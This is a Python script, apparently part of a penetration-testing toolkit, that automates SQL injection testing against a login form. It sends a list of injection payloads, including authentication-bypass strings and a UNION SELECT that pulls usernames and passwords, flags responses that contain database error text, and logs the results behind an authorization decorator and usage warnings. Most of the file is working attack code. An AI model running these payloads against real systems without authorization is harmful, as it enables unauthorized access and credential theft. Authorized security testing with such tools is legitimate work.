#!/usr/bin/env python3
"""
SQL Injection Testing Module
OFFENSIVE TOOL - Authorized penetration testing only
REQUIRES AUTHORIZATION - All operations are logged
"""
import requests
import sys
import os
import json
from datetime import datetime
from urllib.parse import urlparse

# Import centralized authorization service
sys.path.insert(0, os.path.dirname(__file__))
from authorization_service import require_authorization, get_auth_service

@require_authorization('penetration_test')
def sql_injection_test(target_host, target_url=None, user='system'):
    """
    Simulates SQL injection attacks against a target URL.
    Authorization checked on target_host, testing performed on target_url.
    OFFENSIVE TOOL - Use only on authorized test systems.

    Args:
        target_host: Hostname/IP for authorization check (first arg for decorator)
        target_url: Full URL for testing (defaults to target_host if not provided)
        user: Username for audit logging
    """
    # If no target_url provided, use target_host
    if target_url is None:
        target_url = target_host

    payloads = [
        "' OR '1'='1'; -- ",
        "' OR '1'='1'/*",
        "' UNION SELECT username, password FROM users -- ",
        "' AND 1=1 -- ",
        "admin'--",
        "' OR 1=1--",
        "1' OR '1' = '1",
        "' OR 'a'='a",
        "') OR ('1'='1",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL, NULL--",
        "' UNION SELECT NULL, NULL, NULL--"
    ]

    print("[!] ========================================")
    print("[!] SQL INJECTION TEST MODULE")
    print("[!] EDUCATIONAL USE ONLY")
    print("[!] ========================================")
    print()
    print(f"[+] Starting SQL injection test on {target_url}...")
    print(f"[+] Testing {len(payloads)} different payloads...")
    print()

    results = []

    for idx, payload in enumerate(payloads, 1):
        data = {'username': payload, 'password': payload}
        try:
            print(f"[{idx}/{len(payloads)}] Testing payload: {payload[:50]}...")
            response = requests.post(target_url, data=data, timeout=10)

            # Check for common SQL error indicators
            error_indicators = [
                "sql", "mysql", "sqlite", "postgresql", "oracle",
                "syntax error", "database error", "query failed",
                "unexpected", "warning", "fatal"
            ]

            found_indicator = any(indicator in response.text.lower() for indicator in error_indicators)

            result = {
                "payload": payload,
                "status_code": response.status_code,
                "response_length": len(response.text),
                "potential_vulnerability": found_indicator,
                "timestamp": datetime.now().isoformat()
            }

            if found_indicator:
                print(f"    [!] POTENTIAL VULNERABILITY detected!")
                print(f"    Status: {response.status_code}, Length: {len(response.text)}")
            else:
                print(f"    [+] No vulnerability indicators found")

            results.append(result)

        except requests.exceptions.Timeout:
            print(f"    [-] Request timed out")
            results.append({"payload": payload, "error": "timeout"})
        except requests.exceptions.ConnectionError:
            print(f"    [-] Connection error")
            results.append({"payload": payload, "error": "connection_error"})
        except Exception as e:
            print(f"    [-] Error testing payload: {e}")
            results.append({"payload": payload, "error": str(e)})

    save_results(target_url, results)
    print()
    print("[+] SQL injection test completed")
    print(f"[+] Results saved to ./logs/sql_injection_results.log")

    return results

def save_results(target_url, results):
    """Save test results to log file"""
    log_dir = "./logs"
    os.makedirs(log_dir, exist_ok=True)

    log_file = f"{log_dir}/sql_injection_results.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with open(log_file, "a") as f:
        f.write(f"\n{'='*70}\n")
        f.write(f"SQL INJECTION TEST RESULTS\n")
        f.write(f"Timestamp: {timestamp}\n")
        f.write(f"Target URL: {target_url}\n")
        f.write(f"{'='*70}\n\n")

        vulnerabilities_found = 0
        for result in results:
            if result.get('potential_vulnerability'):
                vulnerabilities_found += 1
                f.write(f"[!] POTENTIAL VULNERABILITY\n")
                f.write(f"    Payload: {result['payload']}\n")
                f.write(f"    Status Code: {result['status_code']}\n")
                f.write(f"    Response Length: {result['response_length']}\n\n")
            elif 'error' in result:
                f.write(f"[-] Error with payload: {result['payload']}\n")
                f.write(f"    Error: {result['error']}\n\n")

        f.write(f"\nSummary:\n")
        f.write(f"Total payloads tested: {len(results)}\n")
        f.write(f"Potential vulnerabilities found: {vulnerabilities_found}\n")
        f.write(f"\n{'='*70}\n\n")

    # Save JSON version
    json_file = f"{log_dir}/sql_injection_{int(datetime.now().timestamp())}.json"
    with open(json_file, "w") as jf:
        json.dump({
            "timestamp": timestamp,
            "target_url": target_url,
            "results": results
        }, jf, indent=2)

def main():
    # Display authorization header
    auth_service = get_auth_service()
    print("\n" + "="*70)
    print("  CyberSecToolKit - SQL Injection Tester")
    print("  OFFENSIVE TOOL - Authorization Required")
    print("="*70)
    print(f"Authorization Enforcement: {'ENABLED' if auth_service.authorization_required else 'DISABLED'}")
    print(f"Authorized Targets: {len(auth_service.allowed_targets)} configured")
    print(f"Audit Logging: ENABLED")
    print("="*70)
    print()
    print("[!] WARNING: Only use on authorized test systems!")
    print("[!] Unauthorized testing is illegal!")
    print()

    if len(sys.argv) > 1:
        target_url = sys.argv[1]
    else:
        target_url = input("Enter the target URL (e.g., http://testsite.local/login): ")

    if not target_url:
        print("[-] No target URL provided")
        sys.exit(1)

    # Extract hostname from URL for authorization check
    parsed = urlparse(target_url)
    target_host = parsed.hostname or parsed.netloc or target_url

    print(f"[+] Target: {target_url}")
    print(f"[+] Host for authorization: {target_host}")
    print()

    user = os.getenv('USER', 'system')

    # The decorator will check authorization on target_host and log the attempt
    sql_injection_test(target_host, target_url=target_url, user=user)
    print(f"\n[+] Authorization log: {auth_service.audit_log}")

if __name__ == "__main__":
    main()
